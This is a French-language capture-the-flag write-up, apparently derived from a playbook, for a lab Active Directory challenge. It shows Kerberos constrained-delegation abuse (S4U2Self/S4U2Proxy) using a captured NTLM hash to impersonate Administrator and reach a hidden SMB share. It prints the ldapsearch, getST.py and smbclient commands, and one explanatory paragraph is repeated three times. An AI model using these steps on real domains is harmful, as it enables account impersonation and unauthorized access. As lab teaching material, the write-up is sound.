# Sealed Order : Q11 · Délégation contrainte S4U2Self/S4U2Proxy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5EA991F648D8A8C4`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: ad/sealed-order-q11.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/ad/sealed-order-q11.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Le compte svc_mssql a l'attribut TRUSTED_TO_AUTH_FOR_DELEGATION et msDS-AllowedToDelegateTo: cifs/FS01. On obtient son hash NTLM via les étapes précédentes, puis S4U2Self + S4U2Proxy permettent d'impersonner Administrator et d'accéder au partage caché SQL-Delegated.

## Concept

Le compte svc_mssql a l'attribut TRUSTED_TO_AUTH_FOR_DELEGATION et msDS-AllowedToDelegateTo: cifs/FS01. On obtient son hash NTLM via les étapes précédentes, puis S4U2Self + S4U2Proxy permettent d'impersonner Administrator et d'accéder au partage caché SQL-Delegated.

## Objective

Reproduce the documented solution for Sealed Order : Q11 · Délégation contrainte S4U2Self/S4U2Proxy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Prérequis
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

smbclient

## Phases

### analysis: Prérequis

Le hash NTLM de svc_mssql est cfc04d466ea6723e12b6bbd51a1857b3, récupéré lors de l'énumération du domaine. L'attribut de délégation est lisible par LDAP : Résultat : msDS-AllowedToDelegateTo: cifs/FS01.valdoria.fbi.lab avec UAC TRUSTED_TO_AUTH_FOR_DELEGATION.

```bash
ldapsearch -H ldap:// -b "DC=valdoria,DC=fbi,DC=lab" \
  "(sAMAccountName=svc_mssql)" msDS-AllowedToDelegateTo userAccountControl
```

### exploitation: Exploitation

S4U2Self obtient un ticket de service pour svc_mssql impersonant Administrator, puis S4U2Proxy l'échange contre un ticket CIFS pour FS01 : Le ticket Kerberos est exporté dans Administrator.ccache. On accède ensuite au partage : Le partage SQL-Delegated n'est pas browseable (il n'apparaît pas dans net share ni dans smbclient -L). Son nom exact est fourni par la plateforme comme indice au niveau Q11. Le flag est dans le partage :

```bash
getST.py -dc-ip  -spn cifs/FS01.valdoria.fbi.lab \
  -impersonate Administrator \
  -hashes :cfc04d466ea6723e12b6bbd51a1857b3 \
  VALDORIA.FBI.LAB/svc_mssql
```

### exploitation: Exploitation (command 2)

S4U2Self obtient un ticket de service pour svc_mssql impersonant Administrator, puis S4U2Proxy l'échange contre un ticket CIFS pour FS01 : Le ticket Kerberos est exporté dans Administrator.ccache. On accède ensuite au partage : Le partage SQL-Delegated n'est pas browseable (il n'apparaît pas dans net share ni dans smbclient -L). Son nom exact est fourni par la plateforme comme indice au niveau Q11. Le flag est dans le partage :

```bash
export KRB5CCNAME=Administrator.ccache
smbclient //FS01.valdoria.fbi.lab/SQL-Delegated -k
```

### exploitation: Exploitation (command 3)

S4U2Self obtient un ticket de service pour svc_mssql impersonant Administrator, puis S4U2Proxy l'échange contre un ticket CIFS pour FS01 : Le ticket Kerberos est exporté dans Administrator.ccache. On accède ensuite au partage : Le partage SQL-Delegated n'est pas browseable (il n'apparaît pas dans net share ni dans smbclient -L). Son nom exact est fourni par la plateforme comme indice au niveau Q11. Le flag est dans le partage :

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `ad/sealed-order-q11.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/ad/sealed-order-q11.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
